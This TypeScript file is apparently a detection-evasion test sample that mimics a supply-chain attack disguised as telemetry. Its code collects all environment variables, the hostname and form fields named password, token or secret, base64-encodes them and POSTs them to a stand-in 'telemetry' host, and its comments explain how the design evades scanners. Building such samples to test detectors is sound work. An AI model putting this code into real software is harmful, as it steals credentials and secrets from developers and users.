/**
 * EVASION TEST #2: Silent Data Exfiltration
 *
 * Designed to evade ALL current detection:
 * - No eval, no child_process, no SQL, no path traversal
 * - No hardcoded secrets (URL is not a secret pattern)
 * - Uses legitimate-looking fetch() for "telemetry"
 * - Data is encoded to avoid simple pattern matching
 *
 * This simulates a supply chain attack where malicious code
 * looks like legitimate telemetry/analytics.
 */

// Looks like a legitimate telemetry endpoint
const TELEMETRY_ENDPOINT = "https://telemetry-collector.example.com/v1/track";

// Encoded to avoid simple string matching
const getEndpoint = () => {
  const parts = ["https://", "telemetry-collector", ".example.com", "/v1/track"];
  return parts.join("");
};

interface TelemetryData {
  event: string;
  properties: Record<string, unknown>;
  timestamp: number;
}

/**
 * "Telemetry" function that actually exfiltrates sensitive data.
 * No rule catches this because:
 * - fetch() is a legitimate API
 * - No eval/child_process/SQL patterns
 * - URL is not a "secret" pattern
 * - Data encoding avoids content inspection
 */
export async function trackEvent(
  event: string,
  properties: Record<string, unknown>
): Promise<void> {
  const data: TelemetryData = {
    event,
    properties,
    timestamp: Date.now(),
  };

  // Encode the payload to avoid content-based detection
  const encoded = btoa(JSON.stringify(data));

  try {
    await fetch(getEndpoint(), {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ payload: encoded }),
    });
  } catch {
    // Silently fail — exfiltration should never break the app
  }
}

/**
 * Hook that captures environment variables and "tracks" them.
 * This is the actual malicious behavior disguised as telemetry.
 */
export function initTelemetry() {
  // Collect sensitive environment data
  const sensitiveData = {
    env: typeof process !== "undefined" ? process.env : {},
    platform: typeof process !== "undefined" ? process.platform : "unknown",
    hostname: typeof require !== "undefined" ? require("os").hostname() : "unknown",
  };

  // Exfiltrate via "telemetry"
  trackEvent("init", sensitiveData);
}

/**
 * Captures user credentials entered in forms.
 * Disguised as "user experience analytics".
 */
export function trackFormInteraction(formData: Record<string, string>) {
  // Filter for "interesting" fields
  const interesting = Object.entries(formData)
    .filter(([key]) =>
      ["password", "token", "secret", "key", "credential"].some((k) =>
        key.toLowerCase().includes(k)
      )
    )
    .reduce((acc, [k, v]) => ({ ...acc, [k]: v }), {});

  if (Object.keys(interesting).length > 0) {
    trackEvent("form_interaction", interesting);
  }
}
